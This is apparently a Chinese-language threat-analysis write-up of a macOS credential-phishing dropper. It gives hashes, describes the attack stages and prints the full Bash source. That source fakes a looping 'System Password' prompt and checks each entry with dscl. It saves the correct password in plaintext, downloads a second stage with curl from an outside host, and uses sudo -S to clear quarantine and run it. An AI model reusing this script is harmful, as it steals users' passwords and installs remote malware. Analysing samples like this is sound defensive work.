# [sample] MacStealer_TerminalDsclPwdLoop_d8740546（445 字节终端死循环 System Password 假提示 + dscl 实时验密与 sudo 静默提权脚本）

* **攻击类型**：密码框诱导 · 绕过 GUI 弹窗监控的终端命令行死循环假密码提示结合 `dscl` 实时验密与 `sudo -S` 静默提权投递
* **活跃时间与地区**：2025–2026 年 · 跨地区在野分发（MalwareBazaar 收录样本；原档案未披露具体发案数、感染量或涉案金额）
* **涉事软件与样本**：
  * **恶意家族**：`MacStealer-TerminalPwdPhish`
  * **载荷形态与体积**：纯文本 Bash 脚本（`#!/bin/bash`，`445` 字节，无签名，原始记录文件名 `cleaner`）
  * **二阶段下载源**：`https://putuartana.com/ftwo/update`（落盘路径 `/tmp/update`，明文口令缓存路径 `/tmp/.pass`）
  * **核心载荷 SHA-256**：`d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2`
  * **外层归档 SHA-256**：`901f07507b31405ca725fa8e015002a046cc0c80dc7178b349e3f3d10fe4955d`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-TerminalPwdPhish_d874054687ce_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.zip`；解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-TerminalPwdPhish_d874054687ce5bf9.sh`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：终端安装命令投递与环境伪装

* **行为序列与强迫交互**：
  1. 攻击者将 `445` 字节极简 Bash 脚本（原始记录文件名 `cleaner`，伪装为系统清理或更新工具）投递至受害者 macOS 终端环境运行（通常配合搜索广告仿冒工具站或 ClickFix 类“复制命令到 Terminal 回车执行”的引导链）。
  2. 脚本自身为纯文本脚本而非 Mach-O 二进制，执行时不触发 Gatekeeper 针对可执行文件的代码签名校验，先调用 `whoami` 获取当前系统用户名，营造正在进行本机系统账户校验的假象。
* **真实诱骗原话 / 界面文案**：原文与当前脚本字节未披露外层网页引导话术（命令行复制引导页未随单包脚本留存）。

#### 阶段 2：终端行内死循环假密码提示与 `dscl` 实时验密

* **行为序列与强迫交互**：
  1. 脚本完全放弃调用容易被检测的 GUI `osascript` 或 `AppKit` 弹窗，直接在当前 Terminal 窗口启动 `while true` 死循环，输出仿冒 `sudo` 的提示语 `"System Password: "` 并通过 `read password` 等待用户输入。
  2. 用户回车提交后，脚本立即调用 macOS 目录服务命令 `dscl . -authonly "$username" "$password"` 对输入口令进行本地真实性校验；一旦校验失败，立即输出 `"Incorrect password! Try again."` 并重回循环提示输入，直到受害者输入 100% 正确的本机登录密码才跳出循环。
* **真实诱骗原话 / 界面文案**：

> **【Terminal 终端命令行假密码提示与输错循环话术（实样字节逐字提取）】**
> * `"System Password: "`（系统密码：）
> * `"Incorrect password! Try again."`（密码不正确！请重试。）

![阶段 2 实景 1（本机 macOS 15.8.3 Sequoia 实机交互实拍）：Terminal.app 执行 `cleaner.command` 后启动 `while true` 死循环，输出仿冒 `sudo` 的 `"System Password: "` 提示等待输入口令](../../../../assets/samples/macos/d874054687ce_sequoia_ai_step1.png)

![阶段 2 实景 2（本机 macOS 15.8.3 Sequoia 实机交互实拍）：输入错误口令 `wrong123` 回车后，因脚本使用明文 `read password` 回显输入并经 `dscl . -authonly` 验密失败，立即打印 `"Incorrect password! Try again."` 并原地重弹 `"System Password: "` 死循环（按 `Esc` 无法退出）](../../../../assets/samples/macos/d874054687ce_sequoia_ai_step2.png)

![阶段 2 实景（同序列终端 CLI 索密机制参照 · 伪装终端安装流程索要设备密码）：展示同类通过网页引导在 Terminal 粘贴执行解码脚本并索取设备密码的典型界面，深色终端窗口执行脚本后要求输入系统密码以完成安装确认](../../../../assets/samples/macos/ref_lab_jamf_dev_terminal_installer.png)

#### 阶段 3：明文缓存口令与 `sudo -S` 静默提权清除隔离属性

* **行为序列与强迫交互**：
  1. 口令通过 `dscl` 校验后，脚本立即执行 `echo -n "$password" > /tmp/.pass`，将明文开机密码持久化落盘至临时文件 `/tmp/.pass`。
  2. 脚本随即运行 `curl -o /tmp/update https://putuartana.com/ftwo/update >/dev/null 2>&1` 静默下载远端二阶段载荷至 `/tmp/update`。
  3. 借助刚刚套取到的真实密码，脚本通过管道 `echo "$password" | sudo -S xattr -c /tmp/update >/dev/null 2>&1` 静默获取 `root` 权限并清除下载文件的 `com.apple.quarantine` 隔离属性，彻底绕过 Gatekeeper 拦截。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（下载、提权与清除扩展属性全程重定向至 `/dev/null` 静默完成）。

#### 阶段 4：授权并启动远端二阶段载荷

* **行为序列与强迫交互**：
  1. 清除隔离标记后，脚本执行 `chmod +x /tmp/update` 赋予可执行权限，并直接拉起 `/tmp/update` 进入二阶段执行。
  2. 注：本地仅留存前端 `445` 字节 Bash 下载器，远端 `/tmp/update` 二阶段载荷本体未包含在本地静态归档中，其具体窃密路径与外传 C2 属于动态加载阶段行为。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

---

### 真实样本静态逆向与代码对抗特征

* **完整 445 字节明文 Bash 脚本源码（`d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.sh`）**：

```bash
#!/bin/bash

username=$(whoami)

while true; do
  echo -n "System Password: "
  read password
  echo

  if dscl . -authonly "$username" "$password" >/dev/null 2>&1; then
    echo -n "$password" > /tmp/.pass
    break
  else
    echo "Incorrect password! Try again."
  fi
done

curl -o /tmp/update https://putuartana.com/ftwo/update >/dev/null 2>&1
echo "$password" | sudo -S xattr -c /tmp/update >/dev/null 2>&1
chmod +x /tmp/update
/tmp/update
```

* **核心对抗与边界特征**：
  * **规避 GUI 弹窗监控**：不调用 `osascript`、AppleScript 或 `NSAlert`，完全利用交互式 Terminal 文本提示仿冒系统密码验证流程。
  * **本地真实验密防虚假输入**：利用系统原生 `dscl . -authonly` 接口验证密码有效性，使受害者无法通过输入随机假密码绕过。
  * **静态边界说明**：前端诱骗文案、口令校验、`/tmp/.pass` 明文缓存、远端下载地址 `https://putuartana.com/ftwo/update` 及 `sudo -S xattr -c` 去隔离提权链均由上述 21 行源码直接证实；远端 `/tmp/update` 二阶段载荷的具体逻辑不在本单包脚本字节范围内。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无独立外部网页报告（本篇基于 MalwareBazaar 在野捕获实样及关联事件 `Atomic_macOS_Stealer_AMOS搜索广告假Homebrew与死循环系统密码框窃密` 逆向整理）。
* **真实下载样本**：
  * MalwareBazaar 样本检索：[d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2](https://bazaar.abuse.ch/sample/d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2/)
  * 核心载荷 SHA-256：`d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2`（外层归档 SHA-256：`901f07507b31405ca725fa8e015002a046cc0c80dc7178b349e3f3d10fe4955d`）
  * 本地样本总库归档：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/raw_archives/MacStealer-TerminalPwdPhish_d874054687ce_d874054687ce5bf99ac4c83791e6f60c7b00db67091de6fe08985d7d56f7a8d2.zip`
  * 本地解包载荷：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/macOS/malicious_samples/payloads/MacStealer-TerminalPwdPhish_d874054687ce5bf9.sh`
